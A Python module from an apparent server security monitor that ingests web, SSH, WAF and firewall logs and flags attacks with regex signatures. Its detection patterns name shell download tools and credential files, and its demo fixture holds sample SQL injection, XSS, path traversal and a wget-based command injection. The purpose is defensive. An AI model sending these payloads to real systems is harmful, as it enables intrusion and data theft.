"""Read nginx, sshd and fail2ban logs into the event store."""
from __future__ import annotations

import random
import json
import ipaddress
import re
import time
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Dict, Iterable, List, Optional, Tuple
from urllib.parse import unquote

from .store import Store
from ..timestamps import log_epoch
from ..rules import RULES, COMPILED

DEFAULT_SOURCES = [
    "/var/log/nginx/access.log",
    "/var/log/apache2/access.log",
    "/var/log/apache2/other_vhosts_access.log",
    "/var/log/httpd/access_log",
    "/var/log/apache2/error.log",
    "/var/log/httpd/error_log",
    "/var/log/nitro/suricata/eve.json",
    "/var/log/suricata/eve.json",
    "/var/log/auth.log",
    "/var/log/secure",
    "/var/log/fail2ban.log",
    "/var/log/ufw.log",
    "/var/log/firewalld",
    "/var/log/messages",
    "/var/log/kern.log",
    "/var/log/nginx/error.log",
    "/var/log/modsec_audit.log",
    "/var/log/nitro/waf/audit.log",
    "/var/log/nginx/modsec_audit.log",
    "/var/log/modsecurity/audit.log",
]

COMBINED = re.compile(
    r'(?P<ip>\S+) \S+ \S+ \[(?P<ts>[^\]]+)\] "(?P<method>[A-Z]+) (?P<path>\S+)[^"]*" '
    r'(?P<status>\d{3}) (?P<size>\S+)(?: "(?P<ref>[^"]*)" "(?P<ua>[^"]*)")?'
)
SSH_FAIL = re.compile(
    r"(?i)Failed (?:(?:password|keyboard-interactive/pam) for (?:invalid user )?|publickey for invalid user )(?P<user>\S+) from (?P<ip>[\w.:]+) port")
SSH_INVALID = re.compile(r"(?i)Invalid user (?P<user>\S+) from (?P<ip>[\w.:]+)")
SSH_OK = re.compile(r"(?i)Accepted (?:password|publickey) for (?P<user>\S+) from (?P<ip>[\w.:]+)")
F2B_BAN = re.compile(r"(?i)\bBan (?P<ip>[0-9a-f.:]+)")

# code, name, severity, pattern on "path user-agent message"
ATTACKS: List[Tuple[str, str, str, str]] = [
    ("WEB-SQLI", "SQL injection", "critical",
     r"(?i)(union[\s+]+select|or[\s+]+1=1|information_schema|sleep\(|benchmark\(|"
     r"'\s*or\s*'1'='1|xp_cmdshell)"),
    ("WEB-RCE", "Remote command execution", "critical",
     r"(?i)(;\s*(wget|curl|bash|sh|nc)\b|\|bash|/bin/sh|cmd\.exe|\$\{jndi:)"),
    ("WEB-XSS", "Cross-site scripting", "high",
     r"(?i)(<script|javascript:|onerror\s*=|onload\s*=|%3cscript)"),
    ("WEB-TRAVERSAL", "Path traversal", "high",
     r"(?i)(\.\./|%2e%2e%2f|\.\.\\|%252e%252e)"),
    ("WEB-LFI", "File inclusion attempt", "high",
     r"(?i)(php://|data://|expect://|phar://|/etc/passwd|/proc/self/environ)"),
    ("WEB-SHELL", "Web shell probe", "high",
     r"(?i)(/(shell|cmd|c99|r57|wso|alfa)\.(php|jsp|aspx))"),
    ("WEB-SENSITIVE", "Secret or backup file probe", "high",
     r"(?i)(\.env\b|\.git/|\.svn/|wp-config\.php|\.sql\b|\.bak\b|\.old\b|"
     r"id_rsa|\.htpasswd|config\.php\.bak|/backup)"),
    ("WEB-HONEYPOT", "Honeypot decoy hit", "high",
     r"(?i)/admin-trap\b"),
    ("WEB-ADMIN", "Admin panel probe", "medium",
     r"(?i)(/phpmyadmin|/wp-admin|/wp-login|/adminer|/manager/html|/server-status|"
     r"/xmlrpc\.php|/actuator|/\.well-known/security)"),
    ("WEB-SCANNER", "Vulnerability scanner", "medium",
     r"(?i)(sqlmap|nikto|nmap|gobuster|nuclei|masscan|zgrab|acunetix|dirbuster|"
     r"wpscan|wphunter|hydra|metasploit|burpsuite|burp|owasp|zap|arachni|"
     r"skipfish|w3af|openvas)"),
    ("WEB-XSS-SCANNER", "Scanner probe", "low",
     r"(?i)(%3C|%3E|%00|<script>alert)"),
]
ATTACK_BY_CODE = {code: (name, sev) for code, name, sev, _rx in ATTACKS}

OS_PATTERNS = [
    (r"Windows NT 10", "Windows 10/11"),
    (r"Windows NT 6\.3", "Windows 8.1"),
    (r"Windows NT 6\.1", "Windows 7"),
    (r"Windows", "Windows"),
    (r"iPhone|iPad", "iOS"),
    (r"Android", "Android"),
    (r"Mac OS X|Macintosh", "macOS"),
    (r"CrOS", "ChromeOS"),
    (r"Ubuntu", "Ubuntu"),
    (r"Fedora", "Fedora"),
    (r"Linux", "Linux"),
    (r"curl/", "Linux (curl)"),
    (r"python-requests|python-urllib", "Script (Python)"),
    (r"Go-http-client", "Script (Go)"),
    (r"sqlmap", "Tool (sqlmap)"),
    (r"nikto|nuclei|nmap|gobuster|masscan", "Scanner"),
    (r"bot|crawler|spider", "Bot"),
]


def guess_os(user_agent: str) -> str:
    for pattern, label in OS_PATTERNS:
        if re.search(pattern, user_agent or "", re.I):
            return label
    return "Unknown"


BROWSER_PATTERNS = [
    (r"Edg/|Edge/", "Microsoft Edge"),
    (r"OPR/|Opera", "Opera"),
    (r"SamsungBrowser", "Samsung Browser"),
    (r"Firefox/", "Firefox"),
    (r"Chrome/|CriOS/", "Chrome"),
    (r"Safari/", "Safari"),
    (r"curl/", "curl (script)"),
    (r"Wget/", "Wget (script)"),
    (r"python-requests|python-urllib|aiohttp", "Python script"),
    (r"Go-http-client", "Go script"),
    (r"sqlmap", "sqlmap (attack tool)"),
    (r"nikto|nuclei|nmap|gobuster|masscan|zgrab|wpscan|dirb", "Scanner tool"),
    (r"bot|crawler|spider", "Bot / crawler"),
]


def guess_browser(user_agent: str) -> str:
    for pattern, label in BROWSER_PATTERNS:
        if re.search(pattern, user_agent or "", re.I):
            return label
    return "Unknown"


def guess_tool(user_agent: str) -> str:
    """Return a scanner or script name, or an empty string."""
    ua = user_agent or ""
    for label, pattern in (("sqlmap", r"sqlmap"), ("nikto", r"nikto"),
                           ("nuclei", r"nuclei"), ("nmap", r"nmap"),
                           ("gobuster", r"gobuster"), ("masscan", r"masscan"),
                           ("zgrab", r"zgrab"), ("wpscan", r"wpscan"),
                           ("dirbuster", r"dirbuster"), ("curl", r"curl/"),
                           ("python", r"python-requests|python-urllib"),
                           ("go-http", r"Go-http-client")):
        if re.search(pattern, ua, re.I):
            return label
    return ""


def guess_device(user_agent: str) -> str:
    ua = (user_agent or "").lower()
    if any(k in ua for k in ("bot", "crawler", "spider", "sqlmap", "nikto", "nmap")):
        return "Tool"
    if any(k in ua for k in ("mobile", "iphone", "android")):
        return "Mobile"
    if any(k in ua for k in ("curl", "python", "go-http", "wget")):
        return "Script"
    return "Desktop"


def classify(path: str, user_agent: str, message: str) -> Tuple[str, str, str]:
    original = " ".join([path or "", user_agent or "", message or ""])[:32768]
    text = " ".join([original, unquote(original), unquote(unquote(original)), original.replace("+", " ")])
    for code, name, severity, pattern in ATTACKS:
        if re.search(pattern, text):
            return code, name, severity
    # Reuse the CLI signature catalog for APIs and less common payloads.
    # Existing live codes remain stable for dashboards and saved filters.
    for rule in RULES:
        if "web" in rule.sources and any(pattern.search(text) for pattern in COMPILED[rule.id]):
            return (rule.id[:-4] if rule.id.endswith("-001") else rule.id), rule.title, rule.severity
    from .. import nitrocrs
    found=nitrocrs.inspect(original)
    if found['rules']:
        rule=found['rules'][0]
        return rule['code'], rule['name'], 'high'
    return "WEB-OTHER", "Other request", "low"


def _epoch(local: str) -> float:
    try:
        dt = datetime.strptime(local.strip(), "%d/%b/%Y:%H:%M:%S %z")
        return dt.timestamp()
    except ValueError:
        return time.time()


def _iso(epoch: float) -> str:
    return datetime.fromtimestamp(epoch, timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def web_event(line: str) -> Optional[Dict[str, Any]]:
    match = COMBINED.search(line)
    if not match:
        return None
    epoch = _epoch(match.group("ts"))
    ua = match.group("ua") or ""
    path = match.group("path") or ""
    decoded = unquote(path)
    status = int(match.group("status"))
    code, name, severity = classify(f"{path} {decoded}", ua, line)
    if status >= 500 and code == "WEB-OTHER":
        severity = "low"
        code, name = "WEB-ERROR", "Server error"
    return {
        "epoch": epoch, "ts": _iso(epoch), "ip": match.group("ip"),
        "method": match.group("method"), "path": path, "status": status,
        "user_agent": ua, "os": guess_os(ua), "device": guess_device(ua),
        "attack": name, "attack_code": code, "severity": severity,
        "source": "nginx", "target": path.split("?")[0][:120], "raw": line[:1000],
    }


def auth_event(line: str) -> Optional[Dict[str, Any]]:
    epoch = time.time()
    match = SSH_FAIL.search(line) or SSH_INVALID.search(line)
    if match:
        return {
            "epoch": epoch, "ts": _iso(epoch), "ip": match.group("ip"),
            "method": "SSH", "path": "sshd", "status": 401, "target": "sshd",
            "user": match.group("user"), "os": "Unknown", "device": "Remote host",
            "attack": "SSH password brute force", "attack_code": "AUTH-SSH-FAIL",
            "severity": "high", "source": "auth", "raw": line[:1000],
        }
    match = SSH_OK.search(line)
    if match:
        return {
            "epoch": epoch, "ts": _iso(epoch), "ip": match.group("ip"),
            "method": "SSH", "path": "sshd", "status": 200, "target": "sshd",
            "user": match.group("user"), "os": "Unknown", "device": "Remote host",
            "attack": "SSH login accepted", "attack_code": "AUTH-SSH-OK",
            "severity": "info", "source": "auth", "raw": line[:1000],
        }
    return None



def audit_event(record: str) -> Optional[Dict[str, Any]]:
    """ModSecurity v3 JSON or complete native serial audit transaction."""
    if record.lstrip().startswith("{"):
        try:
            data = json.loads(record)
            tx = data.get("transaction", {})
            if not isinstance(tx, dict):
                return None
            ip = str(ipaddress.ip_address(tx.get("client_ip", "")))
            request = tx.get("request") or {}
            target = str(request.get("uri", "WAF"))
            messages = tx.get("messages") or []
            if not isinstance(messages, list) or not messages:
                return None
            messages = [m for m in messages if isinstance(m, dict)]
            if not messages:
                return None
            evidence = " ".join(str(m.get("message", "")) + " " + str(m.get("details", {})) for m in messages)
            body=request.get("body", "")
            if isinstance(body,(dict,list)):body=json.dumps(body,default=str)
            if isinstance(body,str):evidence += " "+body[:32768]
            refs = []
            for message in messages:
                details = message.get("details") or {}
                if isinstance(details, dict) and details.get("ruleId"):
                    refs.append(str(details["ruleId"]))
            intervention = tx.get("intervention") or {}
            blocked = (tx.get("is_interrupted") is True or
                       isinstance(intervention, dict) and intervention.get("disruptive") is True or
                       "access denied" in evidence.lower())
            epoch, inferred = log_epoch(str(tx.get("time_stamp", "")))
        except (ValueError, TypeError, AttributeError):
            return None
    else:
        # Section A: [timestamp] unique-id client-ip client-port server-ip server-port
        match = re.search(r"--[^\n]+-A--\r?\n\[([^]\n]+)\]\s+\S+\s+(\S+)\s+\d+", record)
        if not match or "-H--" not in record:
            return None
        try:
            ip = str(ipaddress.ip_address(match[2]))
        except ValueError:
            return None
        epoch, inferred = log_epoch(match[1])
        evidence = record.split("-H--", 1)[1].split("\n--", 1)[0]
        body_match=re.search(r"--[^\n]+-C--\r?\n(.*?)(?=\r?\n--[^\n]+-[A-Z]--)",record,re.S)
        if body_match:evidence += " "+body_match[1][:32768]
        if "ModSecurity:" not in evidence:
            return None
        blocked = "access denied" in evidence.lower()
        refs = re.findall(r'\[id "([^"\n]+)"\]', evidence)
        uri = re.search(r'\[uri "([^"\n]+)"\]', evidence)
        target = uri[1] if uri else "WAF"
    code, name, _ = classify(target, "", evidence)
    if code == "WEB-OTHER":
        code, name = "WAF-RULE-" + (refs[0] if refs else "UNKNOWN"), "ModSecurity rule match"
    return {"epoch": epoch, "ts": _iso(epoch), "ip": ip, "method": "WAF",
            "path": target, "status": 403 if blocked else None, "target": target,
            "attack": name, "attack_code": code, "severity": "info",
            "source": "modsecurity", "raw": record[:4000],
            "enforcement": "block" if blocked else "detect",
            "rule_ref": ", ".join(dict.fromkeys(refs))[:250], "time_inferred": int(inferred)}


def defense_event(line: str) -> Optional[Dict[str, Any]]:
    """Normalize explicit enforcement evidence, never infer a block from HTTP 403."""
    low = line.lower()
    source = action = ip = target = rule_id = ""
    match = re.search(r"\[(?P<jail>[^]\n]+)\]\s+(?P<action>Ban|Unban)\s+(?P<ip>[0-9a-fA-F:.]+)\b", line)
    if "fail2ban" in low and match:
        source, action = "fail2ban", match['action'].lower()
        ip, target = match['ip'], match['jail']
        code, name = ("F2B-BAN", "Fail2ban ban") if action == "ban" else ("F2B-UNBAN", "Fail2ban unban")
    elif ("[ufw block]" in low or "[ufw reject]" in low or
          re.search(r"(?:NITRO_FIREWALLD|NITRO_GEO|NITRO|IPTABLES)[ _:-]*(?:DROP|BLOCK|REJECT)", line, re.I)):
        match = re.search(r"\bSRC=([^\s]+)", line)
        if not match:
            return None
        source = "ufw" if "[ufw " in low else "firewalld" if "nitro_firewalld" in low else "iptables"
        action, ip = "block", match[1]
        port = re.search(r"\bDPT=(\d+)", line)
        proto = re.search(r"\bPROTO=(\w+)", line)
        target = (proto[1] if proto else "packet") + (":" + port[1] if port else "")
        code, name = source.upper() + "-BLOCK", source.upper() + " packet blocked"
    elif "modsecurity" in low and ("access denied" in low or "warning." in low):
        source = "modsecurity"
        action = "block" if "access denied" in low else "detect"
        match = re.search(r"\[client ([^] ]+)\]", line)
        if not match:
            match = re.search(r"\bclient: ([0-9a-fA-F:.]+)", line)
        if not match:
            return None
        ip = match[1]
        rid = re.search(r'\[id "([^"\n]+)"\]', line)
        uri = re.search(r'\[uri "([^"\n]+)"\]', line)
        rule_id, target = rid[1] if rid else "", uri[1] if uri else "WAF"
        code, name, _ = classify(target, "", line)
        if code == "WEB-OTHER":
            code, name = "WAF-RULE-" + (rule_id or "UNKNOWN"), "ModSecurity rule match"
    else:
        return None
    try:
        ip = str(ipaddress.ip_address(ip))
    except ValueError:
        return None
    epoch, fallback = log_epoch(line)
    return {"epoch": epoch, "ts": _iso(epoch), "ip": ip, "method": "",
            "path": target, "status": 403 if action in ("ban", "block") else None,
            "target": target, "os": "Unknown", "device": "Remote host",
            "attack": name, "attack_code": code, "severity": "info",
            "source": source, "raw": line[:2000], "enforcement": action,
            "rule_ref": rule_id, "time_inferred": int(fallback)}


def fail2ban_event(line: str) -> Optional[Dict[str, Any]]:
    return defense_event(line)


def parse_line(line: str) -> Optional[Dict[str, Any]]:
    line = line.strip()
    if not line:
        return None
    if line.startswith("{") or re.match(r"--[^\n]+-A--", line):
        return audit_event(line)
    defense = defense_event(line)
    if defense:
        return defense
    if COMBINED.search(line):
        return web_event(line)
    if "sshd" in line or "Failed password" in line or "Invalid user" in line:
        event = auth_event(line)
        if event:
            epoch, fallback = log_epoch(line)
            event.update(epoch=epoch, ts=_iso(epoch), time_inferred=int(fallback))
        return event
    return None


def source_paths(store: Optional[Store] = None) -> List[str]:
    paths = set(DEFAULT_SOURCES)
    paths.update(str(p) for p in Path("/var/log/nginx").glob("*access.log"))
    paths.update(str(p) for p in Path("/var/log/apache2").glob("*access.log"))
    paths.update(str(p) for p in Path("/var/log/apache2").glob("other_vhosts_access.log"))
    paths.update(str(p) for p in Path("/var/log/httpd").glob("*access_log"))
    if store:
        for name in store.setting("monitor_log_paths", "").splitlines()[:20]:
            path = Path(name.strip())
            try:
                path.resolve().relative_to("/var/log")
            except (ValueError, OSError):
                continue
            if path.is_absolute():
                paths.add(str(path))
    # Share discovery with the live view. Resolve and validate every path before
    # ingestion, including custom vhost logs outside /var/log.
    from . import webservers
    for section in webservers.detect().get('sections', []):
        for entry in section.get('access', []) + section.get('error', []):
            path = Path(entry.get('path', ''))
            if path.is_absolute() and webservers._allowed(path):
                paths.add(str(path))
    return sorted(paths)


def detect_sources() -> List[str]:
    return [path for path in source_paths() if Path(path).is_file()]


def ingest(store: Store, paths: Optional[Iterable[str]] = None,
           max_lines: int = 10_000) -> Dict[str, Any]:
    """Read new lines from each file, starting at the last saved offset."""
    files = list(paths) if paths is not None else source_paths(store)
    added = 0
    read = 0
    by_code: Dict[str, int] = {}
    for name in files:
        path = Path(name)
        if not path.is_file():
            continue
        key = f"offset:{path}"
        try:
            offset = int(store.setting(key, "0") or 0)
        except ValueError:
            offset = 0
        try:
            stat = path.stat()
        except OSError:
            continue
        identity = f"{stat.st_dev}:{stat.st_ino}"
        identity_key = f"identity:{path}"
        if stat.st_size < offset or store.setting(identity_key, identity) != identity:
            offset = 0
        store.set_setting(identity_key, identity)
        try:
            with path.open("r", encoding="utf-8", errors="replace") as handle:
                handle.seek(offset)
                lines: List[str] = []
                while len(lines) < max_lines:
                    position = handle.tell()
                    line = handle.readline()
                    if not line:
                        break
                    if not line.endswith("\n"):
                        handle.seek(position)  # writer has not finished this event yet
                        break
                    if re.match(r"^--[^\n]+-A--", line):
                        boundary = line.strip()[:-3] + "Z--"
                        chunks = [line]
                        total = len(line)
                        complete = False
                        while total < 1_048_576:
                            chunk = handle.readline()
                            if not chunk:
                                break
                            chunks.append(chunk)
                            total += len(chunk)
                            if chunk.strip() == boundary:
                                complete = True
                                break
                        if not complete:
                            if total < 1_048_576:
                                handle.seek(position)
                            break
                        line = "".join(chunks)
                    lines.append(line)
                new_offset = handle.tell()
        except OSError:
            continue
        upstream={}
        if path.name in ('auth.log','secure'):
            from .. import upstream_ban
            upstream=upstream_ban.missed_events([line for line in lines if parse_line(line) is None])
        for line in lines:
            read += 1
            if line.lstrip().startswith('{') and '"event_type"' in line and '/suricata/' in name:
                from ..sensors.network import parse_eve
                event=parse_eve(line,store)
                if event:store.set_setting('network_sensor_last_event',str(event['epoch']))
            else:event = parse_line(line)
            if event is None:event=upstream.get(line.strip())
            if event is None:
                continue
            if event.get('source')=='auth' and path.name not in ('auth.log','secure'):
                continue  # Untrusted web/error text must never masquerade as SSH failures.
            # A combined access line from Apache keeps its own layer name.
            low = name.lower()
            if event.get('source') == 'nginx' and ('apache' in low or 'httpd' in low):
                event['source'] = 'apache'
            if store.add_event(event):
                added += 1
                by_code[event["attack_code"]] = by_code.get(event["attack_code"], 0) + 1
                try:
                    from . import siem_export
                    siem_export.export_event(event)
                except Exception:
                    pass
            # Keep each write lock short: a console login or a settings save
            # from another thread must not wait behind a big log batch.
            if read % 500 == 0:
                store.commit()
        store.set_setting(key, str(new_offset))
    store.commit()
    return {"files": len(files), "lines": read, "added": added, "by_attack": by_code}


# ---- demo data --------------------------------------------------------

DEMO_IPS = [
    ("45.155.205.233", "RU", "Russia", "Moscow", "PQ Hosting"),
    ("185.220.101.7", "DE", "Germany", "Frankfurt", "Tor exit node"),
    ("103.145.13.42", "MM", "Myanmar", "Yangon", "Myanmar Post"),
    ("122.176.44.19", "IN", "India", "Mumbai", "Reliance Jio"),
    ("91.240.118.172", "NL", "Netherlands", "Amsterdam", "Serverius"),
    ("167.94.138.99", "US", "United States", "Ashburn", "Censys scanner"),
    ("94.102.49.190", "NL", "Netherlands", "Amsterdam", "Ecatel"),
    ("20.61.18.44", "SG", "Singapore", "Singapore", "Microsoft Azure"),
    ("203.23.1.9", "TH", "Thailand", "Bangkok", "AIS"),
    ("58.187.44.90", "VN", "Vietnam", "Hanoi", "VNPT"),
    ("5.188.206.14", "RU", "Russia", "Saint Petersburg", "Baxet"),
    ("80.94.95.15", "PL", "Poland", "Warsaw", "OVH"),
    ("31.14.44.9", "TR", "Türkiye", "Istanbul", "Turk Telekom"),
    ("196.251.70.8", "ZA", "South Africa", "Johannesburg", "Afrihost"),
    ("175.139.11.70", "MY", "Malaysia", "Kuala Lumpur", "TM Net"),
]
DEMO_REQUESTS = [
    ("GET", "/?", 404, "WEB-ADMIN", "curl/8.4.0"),
    ("GET", "/.env", 404, "WEB-SENSITIVE", "Mozilla/5.0 (X11; Linux x86_64)"),
    ("POST", "/login?user=admin'%20OR%20'1'='1", 200, "WEB-SQLI", "sqlmap/1.7"),
    ("GET", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", 200, "WEB-XSS",
     "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"),
    ("GET", "/download?file=../../etc/passwd", 403, "WEB-TRAVERSAL",
     "python-requests/2.31"),
    ("GET", "/.git/config", 404, "WEB-SENSITIVE", "Go-http-client/1.1"),
    ("GET", "/wp-login.php", 404, "WEB-ADMIN", "nikto/2.5.0"),
    ("POST", "/api/v1/orders?id=1;wget%20http://x/x.sh", 500, "WEB-RCE",
     "Mozilla/5.0 (X11; Ubuntu; Linux x86_64)"),
    ("GET", "/phpmyadmin/index.php", 404, "WEB-ADMIN", "Nuclei - Open-source project"),
    ("GET", "/index.php?page=php://filter/convert.base64-encode/resource=index", 200,
     "WEB-LFI", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)"),
    ("GET", "/uploads/shell.php", 403, "WEB-SHELL", "curl/7.81.0"),
    ("GET", "/admin/config.php.bak", 404, "WEB-SENSITIVE", "masscan/1.3"),
    ("POST", "/wp-login.php", 401, "WEB-ADMIN", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"),
    ("GET", "/api/v2/users/101", 403, "WEB-OTHER", "Mozilla/5.0 (Linux; Android 13)"),
    ("GET", "/api/v2/users/102", 403, "WEB-OTHER", "Mozilla/5.0 (Linux; Android 13)"),
]


def seed_demo(store: Store, hours: int = 24) -> int:
    """Write synthetic events so the console can be shown without a live site."""
    rng = random.Random(20261211)
    now = time.time()
    added = 0
    for ip, cc, country, city, isp in DEMO_IPS:
        store.geo_put(ip, country, cc, city, isp)
    for _ in range(650):
        ip, cc, country, city, isp = rng.choice(DEMO_IPS)
        method, path, status, code, ua = rng.choice(DEMO_REQUESTS)
        epoch = now - rng.random() * hours * 3600
        name, severity = ATTACK_BY_CODE.get(code, ("Other request", "low"))
        event = {
            "epoch": epoch, "ts": _iso(epoch), "ip": ip, "cc": cc,
            "country": country, "city": city, "isp": isp, "method": method,
            "path": path, "status": status, "target": path.split("?")[0][:120],
            "attack": name, "attack_code": code, "severity": severity,
            "source": "demo", "user_agent": ua, "os": guess_os(ua),
            "device": guess_device(ua),
            "raw": f'{ip} - - [{_iso(epoch)}] "{method} {path} HTTP/1.1" {status}',
        }
        if store.add_event(event):
            added += 1
    for ip, *_rest in DEMO_IPS[:4]:
        store.add_ban(ip, "demo: repeated injection attempts", "demo", 720)
    store.commit()
    return added
